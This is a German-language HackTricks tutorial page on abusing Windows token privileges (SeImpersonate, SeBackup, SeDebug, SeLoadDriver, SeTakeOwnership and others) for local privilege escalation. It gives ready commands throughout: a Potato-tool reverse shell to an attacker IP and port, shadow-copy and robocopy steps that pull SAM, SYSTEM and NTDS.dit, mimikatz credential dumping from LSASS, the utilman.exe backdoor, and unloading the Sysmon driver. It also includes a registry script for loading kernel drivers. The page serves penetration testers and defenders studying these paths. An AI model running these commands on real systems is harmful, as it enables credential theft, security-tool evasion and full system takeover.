# <span class="translation-source-anchor" id="abusing-tokens"></span>Missbrauch von Tokens

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tokens"></span>Token

Wenn du **nicht weißt, was Windows-Zugriffstokens sind** , lies diese Seite, bevor du fortfährst:


{{#ref}}
access-tokens.md
{{#endref}}

**Möglicherweise kannst du deine Berechtigungen erweitern, indem du Tokens missbrauchst, die du bereits besitzt.**

### SeImpersonatePrivilege

Dieses Recht ermöglicht einem Prozess, ein Token zu imitieren (aber nicht zu erstellen), wenn er ein Handle für dieses Token erhalten kann. Ein privilegiertes Token lässt sich von einem Windows-Dienst (DCOM) erhalten, indem man ihn dazu bringt, eine NTLM-Authentifizierung bei einem Exploit durchzuführen, wodurch anschließend ein Prozess mit SYSTEM-Rechten ausgeführt werden kann.<sup>[[2]](#references)</sup> Diese Methode lässt sich mit Tools wie [JuicyPotato](https://github.com/ohpe/juicy-potato), [RogueWinRM](https://github.com/antonioCoco/RogueWinRM) (das voraussetzt, dass WinRM deaktiviert ist), [SweetPotato](https://github.com/CCob/SweetPotato) und [PrintSpoofer](https://github.com/itm4n/PrintSpoofer) ausnutzen.

Eine nur an Loopback gebundene Webanwendung kann ein separater Ansatzpunkt für eine erzwungene Authentifizierung sein, wenn ein lokaler Benutzer einen authentifizierten Endpunkt erreichen kann, der unter einer privilegierteren Identität eine Anfrage an eine vom Aufrufer ausgewählte URL sendet. Prüfe die Autorisierung und URL-Beschränkungen des Endpunkts, die tatsächliche Identität des ausgehenden Clients und dessen Authentifizierungsverhalten sowie, ob dieser Client einen vom Benutzer mit geringeren Rechten kontrollierten Listener erreichen kann. Ein aktiviertes `SeImpersonatePrivilege`, ein IIS-Listener oder ein URL-Abrufparameter allein weisen weder ein privilegiertes Token noch einen Weg zur Rechteausweitung nach. Führe diese Prüfung passiv durch; sende während der Erfassung keine Anfragen zur erzwungenen Authentifizierung. Siehe die Dokumentation von Microsoft zu [Clientidentitätswechsel](https://learn.microsoft.com/en-us/windows/win32/secauthz/client-impersonation) und [IIS-Anwendungspoolidentitäten](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities).

Aktuelle Hinweise für Operatoren:

- **JuicyPotato ist veraltet**: Unter Windows 10 1809+/Server 2019+ solltest du je nach noch erreichbarer RPC/COM-Schnittstelle **GodPotato**, **SigmaPotato**, **PrintNotifyPotato**, **RoguePotato**, **SharpEfsPotato/EfsPotato** oder **PrintSpoofer** bevorzugen.
- Wenn du einen Dienst kompromittiert hast, der als **`LOCAL SERVICE`** oder **`NETWORK SERVICE`** ausgeführt wird, und `whoami /priv` ein **gefiltertes Token** ohne `SeImpersonatePrivilege`/`SeAssignPrimaryTokenPrivilege` anzeigt, stelle zuerst den **standardmäßigen Berechtigungssatz** des Kontos wieder her (zum Beispiel mit **FullPowers**) und versuche es anschließend erneut mit der Potato-Toolfamilie.<sup>[[3]](#references)</sup>
- Einige neuere Forks sind für Operatoren benutzerfreundlicher als die ursprünglichen Tools. **SigmaPotato** bietet beispielsweise Reflection- und In-Memory-Ausführung sowie Kompatibilität mit modernen Windows-Versionen, während **PrintNotifyPotato** den PrintNotify-COM-Dienst ausnutzt und oft nützlich ist, wenn der klassische Spooler-Weg deaktiviert ist.

```cmd
FullPowers.exe -c "cmd /c whoami /priv" -z
GodPotato.exe -cmd "cmd /c whoami"
SigmaPotato.exe --revshell <ip> <port>
PrintNotifyPotato.exe whoami
```


{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}


{{#ref}}
juicypotato.md
{{#endref}}

### SeAssignPrimaryPrivilege

Es ähnelt stark **SeImpersonatePrivilege** und verwendet dieselbe **Methode** , um ein privilegiertes Token zu erhalten.\
Dieses Recht ermöglicht es dann, einem neuen oder angehaltenen Prozess ein **primäres Token zuzuweisen** . Mit dem privilegierten Identitätswechsel-Token kannst du ein primäres Token ableiten (DuplicateTokenEx).\
Mit dem Token können Sie mit „CreateProcessAsUser“ einen **neuen Prozess** erstellen oder einen Prozess angehalten erstellen und das **Token festlegen** (im Allgemeinen können Sie das primäre Token eines laufenden Prozesses nicht ändern).<sup>[[2]](#references)</sup>

### SeTcbPrivilege

Wenn Sie dieses Token aktiviert haben, können Sie **KERB_S4U_LOGON** verwenden, um ein **Impersonation-Token** für einen beliebigen anderen Benutzer zu erhalten, ohne dessen Anmeldedaten zu kennen, und dem Token **eine beliebige Gruppe** (Administratoren) hinzufügen, die **Integritätsstufe** des Tokens auf „**mittel**“ setzen und dieses Token dem **aktuellen Thread** zuweisen (SetThreadToken).<sup>[[2]](#references)</sup>

### SeBackupPrivilege

Dieses Privileg bewirkt, dass das System für jede Datei **vollen Lesezugriff** gewährt (auf Leseoperationen beschränkt). Es wird dazu verwendet, **die Passwort-Hashes lokaler Administratorkonten** aus der Registrierung auszulesen. Anschließend können Tools wie „**psexec**“ oder „**wmiexec**“ mit dem Hash verwendet werden (Pass-the-Hash-Technik). Diese Technik scheitert jedoch unter zwei Bedingungen: wenn das lokale Administratorkonto deaktiviert ist oder wenn eine Richtlinie administrative Rechte für lokale Administratoren entfernt, die sich remote verbinden.<sup>[[2]](#references)</sup>\
In der Praxis ist der zuverlässigste integrierte Ablauf in der Regel **VSS + `robocopy /b`**: Erstellen Sie eine Schattenkopie und machen Sie sie verfügbar, kopieren Sie dann `SAM`/`SYSTEM` oder `NTDS.dit` im **Sicherungsmodus**, wodurch die Datei-ACLs umgangen werden.<sup>[[4]](#references)</sup>

```cmd
:: shadow.txt
set context persistent nowriters
add volume c: alias tk
create
expose %tk% z:

:: then copy sensitive files from the snapshot
diskshadow /s shadow.txt
robocopy /b z:\Windows\System32\Config C:\temp SAM SYSTEM SECURITY
robocopy /b z:\Windows\NTDS C:\temp ntds.dit
```

Sie können dieses Privileg **missbrauchen** , indem Sie:

- [https://github.com/Hackplayers/PsCabesha-tools/blob/master/Privesc/Acl-FullControl.ps1](https://github.com/Hackplayers/PsCabesha-tools/blob/master/Privesc/Acl-FullControl.ps1)
- [https://github.com/giuliano108/SeBackupPrivilege/tree/master/SeBackupPrivilegeCmdLets/bin/Debug](https://github.com/giuliano108/SeBackupPrivilege/tree/master/SeBackupPrivilegeCmdLets/bin/Debug)
- **IppSec** folgen: [https://www.youtube.com/watch?v=IfCysW0Od8w\&t=2610\&ab_channel=IppSec](https://www.youtube.com/watch?v=IfCysW0Od8w&t=2610&ab_channel=IppSec)
- Oder wie im Abschnitt **Rechteausweitung mit Backup Operators** erklärt:


{{#ref}}
../active-directory-methodology/privileged-groups-and-token-privileges.md
{{#endref}}

### SeRestorePrivilege

Dieses Privileg gewährt **Schreibzugriff** auf jede Systemdatei, unabhängig von der Zugriffssteuerungsliste (ACL) der Datei. Es eröffnet zahlreiche Möglichkeiten zur Rechteausweitung, darunter die Möglichkeit, **Dienste zu ändern**, DLL-Hijacking durchzuführen und über die Image File Execution Options **Debugger** festzulegen, sowie verschiedene weitere Techniken.<sup>[[2]](#references)</sup>

### SeCreateTokenPrivilege

SeCreateTokenPrivilege ist ein mächtiges Privileg, das besonders nützlich ist, wenn ein Benutzer Tokens impersonieren kann, aber auch, wenn SeImpersonatePrivilege fehlt. Diese Fähigkeit beruht darauf, ein Token zu impersonieren, das denselben Benutzer repräsentiert und dessen Integritätsstufe die des aktuellen Prozesses nicht übersteigt.<sup>[[2]](#references)</sup>

**Wichtige Punkte:**

- **Impersonation ohne SeImpersonatePrivilege:** Unter bestimmten Bedingungen lässt sich SeCreateTokenPrivilege für eine Rechteausweitung nutzen, indem Tokens impersoniert werden.
- **Bedingungen für die Token-Impersonation:** Eine erfolgreiche Impersonation setzt voraus, dass das Ziel-Token demselben Benutzer gehört und eine Integritätsstufe aufweist, die höchstens der Integritätsstufe des Prozesses entspricht, der die Impersonation versucht.
- **Erstellung und Änderung von Impersonation-Tokens:** Benutzer können ein Impersonation-Token erstellen und es erweitern, indem sie die SID (Security Identifier) einer privilegierten Gruppe hinzufügen.

### SeLoadDriverPrivilege

Dieses Privileg ermöglicht es einem Prozess, **Gerätetreiber zu laden und zu entladen** , indem ein Registrierungseintrag mit den spezifischen Werten `ImagePath` und `Type` erstellt wird. Da der direkte Schreibzugriff auf `HKLM` (HKEY_LOCAL_MACHINE) eingeschränkt ist, kann stattdessen `HKCU` (HKEY_CURRENT_USER) verwendet werden. Damit der Kernel den Eintrag unter `HKCU` als Treiberkonfiguration erkennt, ist jedoch ein bestimmter Pfad erforderlich.<sup>[[2]](#references)</sup>

Bei modernen Angriffen kommt meist **BYOVD** (Bring Your Own Vulnerable Driver) zum Einsatz: Ein **signierter, aber verwundbarer** Kernel-Treiber wird geladen und anschließend werden dessen IOCTLs verwendet, um Schutzmechanismen zu deaktivieren oder die Ausführung von Code im Kernel zu erreichen. Beachte, dass bei aktuellen Windows-11-/Server-Versionen die **Microsoft-Sperrliste für verwundbare Treiber** und/oder **HVCI/Speicherintegrität** häufig ältere öffentlich bekannte Angriffsketten unwirksam machen. Klassische Beispiele mit `szkg64.sys` sind daher nicht mehr uneingeschränkt zuverlässig.

Dieser Pfad lautet `\Registry\User\<RID>\System\CurrentControlSet\Services\DriverName`, wobei `<RID>` die Relative Identifier (RID) des aktuellen Benutzers ist. Unter `HKCU` muss der gesamte Pfad erstellt und zwei Werte müssen festgelegt werden:<sup>[[2]](#references)</sup>

- `ImagePath`, der Pfad zur auszuführenden Binärdatei
- `Type` mit dem Wert `SERVICE_KERNEL_DRIVER` (`0x00000001`).

**Vorgehensweise:**

1. Aufgrund des eingeschränkten Schreibzugriffs `HKCU` statt `HKLM` verwenden.
2. Den Pfad `\Registry\User\<RID>\System\CurrentControlSet\Services\DriverName` unter `HKCU` erstellen, wobei `<RID>` die Relative Identifier (RID) des aktuellen Benutzers bezeichnet.
3. `ImagePath` auf den Ausführungspfad der Binärdatei setzen.
4. `Type` den Wert `SERVICE_KERNEL_DRIVER` (`0x00000001`) zuweisen.

```python
# Example Python code to set the registry values
import winreg as reg

# Define the path and values
path = r'Software\YourPath\System\CurrentControlSet\Services\DriverName' # Adjust 'YourPath' as needed
key = reg.OpenKey(reg.HKEY_CURRENT_USER, path, 0, reg.KEY_WRITE)
reg.SetValueEx(key, "ImagePath", 0, reg.REG_SZ, "path_to_binary")
reg.SetValueEx(key, "Type", 0, reg.REG_DWORD, 0x00000001)
reg.CloseKey(key)
```

Weitere Möglichkeiten, dieses Privileg auszunutzen: [https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges#seloaddriverprivilege](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges#seloaddriverprivilege)

### SeTakeOwnershipPrivilege

Ähnlich wie **SeRestorePrivilege** ermöglicht dieses Privileg einem Prozess in erster Linie, **das Eigentum an einem Objekt zu übernehmen**. Dadurch wird die Anforderung eines expliziten diskretionären Zugriffs umgangen, indem WRITE_OWNER-Zugriffsrechte gewährt werden. Dabei wird zunächst das Eigentum am gewünschten Registrierungsschlüssel übernommen, um Schreibzugriff zu erhalten. Anschließend wird die DACL so geändert, dass Schreibvorgänge möglich sind.<sup>[[2]](#references)</sup>

```bash
takeown /f 'C:\some\file.txt' #Now the file is owned by you
icacls 'C:\some\file.txt' /grant <your_username>:F #Now you have full access
# Use this with files that might contain credentials such as
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software
%WINDIR%\repair\security
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
c:\inetpub\wwwwroot\web.config
```

### SeDebugPrivilege

Dieses Privileg ermöglicht das **Debuggen anderer Prozesse**, einschließlich des Lesens und Schreibens im Speicher. Mit diesem Privileg lassen sich verschiedene Strategien zur Speicherinjektion einsetzen, die den meisten Antiviren- und Host-Intrusion-Prevention-Lösungen entgehen können.<sup>[[2]](#references)</sup>

Bei modernen Windows-Versionen reicht `SeDebugPrivilege` in der Regel aus, um **nicht geschützte SYSTEM-Prozesse** zu öffnen und ihre Tokens zu duplizieren. Es ist jedoch **keine** Garantie dafür, dass du auf **LSASS** zugreifen kannst. Wenn **RunAsPPL / LSA Protection** aktiviert ist, können nicht geschützte Prozesse LSASS weder auslesen noch Code darin einschleusen, selbst wenn `SeDebugPrivilege` vorhanden ist. In diesem Fall kannst du ein Token von einem anderen, nicht durch PPL geschützten SYSTEM-Prozess stehlen oder stattdessen eine PPL-Umgehung/BYOVD-Angriffskette verwenden, anstatt davon auszugehen, dass `procdump` funktioniert. Ein vollständiges Beispiel zum Kopieren eines Tokens mit `SeDebugPrivilege` + `SeImpersonatePrivilege` findest du auf [dieser Seite](sedebug-+-seimpersonate-copy-token.md).

#### <span class="translation-source-anchor" id="dump-memory"></span>Speicherabbild erstellen

Mit [ProcDump](https://docs.microsoft.com/en-us/sysinternals/downloads/procdump) aus der [SysInternals Suite](https://docs.microsoft.com/en-us/sysinternals/downloads/sysinternals-suite) kannst du den **Speicher eines Prozesses erfassen**. Insbesondere kann dies auf den Prozess **Local Security Authority Subsystem Service (**[**LSASS**](https://en.wikipedia.org/wiki/Local_Security_Authority_Subsystem_Service)**)** zutreffen, der dafür verantwortlich ist, Benutzeranmeldeinformationen zu speichern, sobald sich ein Benutzer erfolgreich an einem System angemeldet hat.

Anschließend können Sie diesen Dump in mimikatz laden, um Passwörter zu erhalten:

```
mimikatz.exe
mimikatz # log
mimikatz # sekurlsa::minidump lsass.dmp
mimikatz # sekurlsa::logonpasswords
```

Ein zuvor gespeicherter, lesbarer LSASS-Dump ist möglicherweise verfügbar, ohne dass das aktuelle Konto berechtigt ist, den laufenden geschützten Prozess auszulesen. Betrachten Sie eine Dump-Datei oder ein ähnlich benanntes Archiv zunächst nur als Hinweis: Überprüfen Sie den Zugriff und den Inhalt und ermitteln Sie anschließend, ob wiederhergestellte Anmeldeinformationen noch gültig sind und einen Kontext mit höheren Berechtigungen ermöglichen. Dateinamen allein beweisen weder, dass ein Archiv einen Dump enthält, noch, dass die Anmeldeinformationen wiederverwendbar sind.

#### RCE

Wenn Sie eine `NT SYSTEM`-Shell erhalten möchten, können Sie Folgendes verwenden:

- [**SeDebugPrivilege-Exploit (C++)**](https://github.com/bruno-1337/SeDebugPrivilege-Exploit)
- [**SeDebugPrivilegePoC (C#)**](https://github.com/daem0nc0re/PrivFu/tree/main/PrivilegedOperations/SeDebugPrivilegePoC)
- [**psgetsys.ps1 (Powershell-Skript)**](https://raw.githubusercontent.com/decoder-it/psgetsystem/master/psgetsys.ps1)

```bash
# Get the PID of a process running as NT SYSTEM
import-module psgetsys.ps1; [MyProcess]::CreateProcessFromParent(<system_pid>,<command_to_execute>)
```

### SeManageVolumePrivilege

Dieses Recht („Volumewartungsaufgaben ausführen“) kann privilegierte Volume-Operationen ermöglichen, garantiert jedoch weder einen lesbaren Handle für das Raw-Volume noch beliebigen Dateizugriff. Geräte-ACLs, der Tokenstatus, die Windows-Version und die angeforderte Operation spielen weiterhin eine Rolle. Eine zulässige Volume-Steuerungsoperation kann stattdessen die Dateisystem-ACLs ändern; dies ist eine verändernde Aktion, die sich potenziell auf das gesamte Volume auswirkt. Auf einem CA-Host erfordert der Missbrauch von Zertifikaten außerdem Zugriff auf nutzbares privates Schlüsselmaterial, und für EFS-geschützte Dateien ist weiterhin ein autorisierter Entschlüsselungs- oder Wiederherstellungsschlüssel erforderlich. Die ausführlichen Voraussetzungen finden Sie weiter unten.<sup>[[5]](#references)</sup>

Ausführliche Techniken und Gegenmaßnahmen finden Sie hier:

{{#ref}}
semanagevolume-perform-volume-maintenance-tasks.md
{{#endref}}

## <span class="translation-source-anchor" id="check-privileges"></span>Berechtigungen überprüfen

```
whoami /priv
```

Die **als „Deaktiviert“ angezeigten Tokens** können in der Regel aktiviert werden. Daher lassen sich häufig sowohl _aktivierte_ als auch _deaktivierte_ Berechtigungen ausnutzen.

### <span class="translation-source-anchor" id="enable-all-the-tokens"></span>Alle Tokens aktivieren

Wenn Sie deaktivierte Berechtigungen haben, können Sie mit dem Skript [**EnableAllTokenPrivs.ps1**](https://raw.githubusercontent.com/fashionproof/EnableAllTokenPrivs/master/EnableAllTokenPrivs.ps1) alle Tokens aktivieren:

```bash
.\EnableAllTokenPrivs.ps1
whoami /priv
```

Oder mit dem in diesem [**Beitrag**](https://www.leeholmes.com/adjusting-token-privileges-in-powershell/) eingebetteten **Skript** .

## <span class="translation-source-anchor" id="table"></span>Tabelle

Vollständige Übersicht der Token-Berechtigungen unter [https://github.com/gtworek/Priv2Admin](https://github.com/gtworek/Priv2Admin); die folgende Zusammenfassung nennt nur direkte Möglichkeiten, die Berechtigung auszunutzen, um eine Administratorsitzung zu erhalten oder vertrauliche Dateien zu lesen.<sup>[[1]](#references)</sup>

| Berechtigung                  | Auswirkungen      | Werkzeug                    | Ausführungspfad                                                                                                                                                                                                                                                                                                                                     | Anmerkungen                                                                                                                                                                                                                                                                                                                        |
| -------------------------- | ----------- | ----------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| **`SeAssignPrimaryToken`** | _**Administrator**_ | Tool eines Drittanbieters          | _„Damit könnte ein Benutzer Token imitieren und mithilfe von Tools wie potato.exe, rottenpotato.exe und juicypotato.exe seine Berechtigungen bis hin zu NT-Systemrechten erweitern.“_                                                                                                                                                                                                      | Vielen Dank an [Aurélien Chalot](https://twitter.com/Defte_) für die Aktualisierung. Ich werde versuchen, es bald in eine stärker an Rezepten orientierte Form zu bringen.                                                                                                                                                                                         |
| **`SeBackup`**             | **Bedrohung**  | _**Integrierte Befehle**_ | Vertrauliche Dateien mit `robocopy /b` oder speziellen, SeBackup-fähigen Kopierhilfsprogrammen lesen.                                                                                                                                                                                                                                                                 | <p>- Besonders geeignet für `SAM`/`SYSTEM`, `SECURITY`, `NTDS.dit` und manchmal `%WINDIR%\MEMORY.DMP`.<br><br>- `robocopy` ist praktisch, aber spezielle SeBackup-Cmdlets/APIs sind bei gesperrten/geöffneten Dateien oft flexibler.</p>                                                                                                   |
| **`SeCreateToken`**        | _**Administrator**_ | Tool eines Drittanbieters          | Mit `NtCreateToken` ein beliebiges Token einschließlich lokaler Administratorrechte erstellen.                                                                                                                                                                                                                                                                          |                                                                                                                                                                                                                                                                                                                                |
| **`SeDebug`**              | _**Administrator**_ | **PowerShell**          | Ein **nicht-PPL** -SYSTEM-Token duplizieren oder den Speicher eines nicht geschützten Prozesses auslesen.                                                                                                                                                                                                                                                                 | <p>Das Auslesen von LSASS wird häufig blockiert, wenn RunAsPPL/LSA Protection aktiviert ist.</p><p>Skript verfügbar bei [FuzzySecurity](https://github.com/FuzzySecurity/PowerShell-Suite/blob/master/Conjure-LSASS.ps1)</p>                                                                                                               |
| **`SeImpersonate`**        | _**Administrator**_ | Tool eines Drittanbieters          | Die **Potato-Familie** bzw. die Named-Pipe-Imitation verwenden, um einen SYSTEM-Prozess zu starten (`PrintSpoofer`, `RoguePotato`, `GodPotato`, `SigmaPotato`, `PrintNotifyPotato` usw.).                                                                                                                                                                                    | <p>Am praktischsten bei Dienstkonten wie IIS APPPOOL, MSSQL, geplanten Tasks oder in jedem Kontext, der bereits über `SeImpersonatePrivilege` verfügt.</p>                                                                                                                                                                            |
| **`SeLoadDriver`**         | _**Administrator**_ | Tool eines Drittanbieters          | <p>1. Einen signierten, aber verwundbaren Kernel-Treiber laden (BYOVD)<br>2. Die IOCTLs des Treibers verwenden, um Kernel-Lese-/Schreibzugriff zu erhalten, Sicherheitstools zu deaktivieren oder die Berechtigungen auf SYSTEM zu erhöhen<br><br>Alternativ lässt sich die Berechtigung nutzen, um sicherheitsrelevante Treiber mit dem integrierten Befehl <code>fltMC</code> zu entladen, z. B. <code>fltMC sysmondrv</code></p>                     | <p>Ältere öffentliche Treiber wie <code>szkg64.sys</code> werden unter modernen Windows-Versionen zunehmend durch die Sperrliste für verwundbare Treiber / HVCI blockiert.</p>                                                                                                                                                                               |
| **`SeRestore`**            | _**Administrator**_ | **PowerShell**          | <p>1. PowerShell/ISE mit aktivierter SeRestore-Berechtigung starten.<br>2. Die Berechtigung mit <a href="https://github.com/gtworek/PSBits/blob/master/Misc/EnableSeRestorePrivilege.ps1">Enable-SeRestorePrivilege</a> aktivieren).<br>3. utilman.exe in utilman.old umbenennen<br>4. cmd.exe in utilman.exe umbenennen<br>5. Die Konsole sperren und Win+U drücken</p> | <p>Der Angriff kann von mancher AV-Software erkannt werden.</p><p>Eine alternative Methode beruht darauf, mit derselben Berechtigung Dienst-Binärdateien im Ordner „Program Files“ zu ersetzen</p>                                                                                                                                                            |
| **`SeTakeOwnership`**      | _**Administrator**_ | _**Integrierte Befehle**_ | <p>1. <code>takeown.exe /f "%windir%\system32"</code><br>2. <code>icacls.exe "%windir%\system32" /grant "%username%":F</code><br>3. cmd.exe in utilman.exe umbenennen<br>4. Die Konsole sperren und Win+U drücken</p>                                                                                                                                       | <p>Der Angriff kann von mancher AV-Software erkannt werden.</p><p>Eine alternative Methode beruht darauf, mit derselben Berechtigung Dienst-Binärdateien im Ordner „Program Files“ zu ersetzen.</p>                                                                                                                                                           |
| **`SeTcb`**                | _**Administrator**_ | Tool eines Drittanbieters          | <p>Token so manipulieren, dass lokale Administratorrechte enthalten sind. SeImpersonate ist möglicherweise erforderlich.</p><p>Noch zu überprüfen.</p>                                                                                                                                                                                                                                     |                                                                                                                                                                                                                                                                                                                                |

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [gtworek/Priv2Admin – Angriffspfade von Windows-Berechtigungen bis zum Administrator](https://github.com/gtworek/Priv2Admin)
- [2] [Token-Berechtigungen für lokale Rechteausweitung missbrauchen](https://github.com/hatRiot/token-priv/blob/master/abusing_token_eop_1.0.txt)
- [3] [itm4n – Gebt mir meine Berechtigungen zurück!, bitte?](https://itm4n.github.io/localservice-privileges/)
- [4] [Microsoft – Robocopy (`/b` umgeht im Sicherungsmodus ACL-Prüfungen für Dateien/Ordner)](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/robocopy)
- [5] [Microsoft – Datenträgerwartungsaufgaben ausführen (SeManageVolumePrivilege)](https://learn.microsoft.com/previous-versions/windows/it-pro/windows-10/security/threat-protection/security-policy-settings/perform-volume-maintenance-tasks)
- [6] [0xdf – HTB: Certificate (SeManageVolumePrivilege → CA-Schlüssel exfiltrieren → Golden Certificate)](https://0xdf.gitlab.io/2025/10/04/htb-certificate.html)

{{#include ../../banners/hacktricks-training.md}}
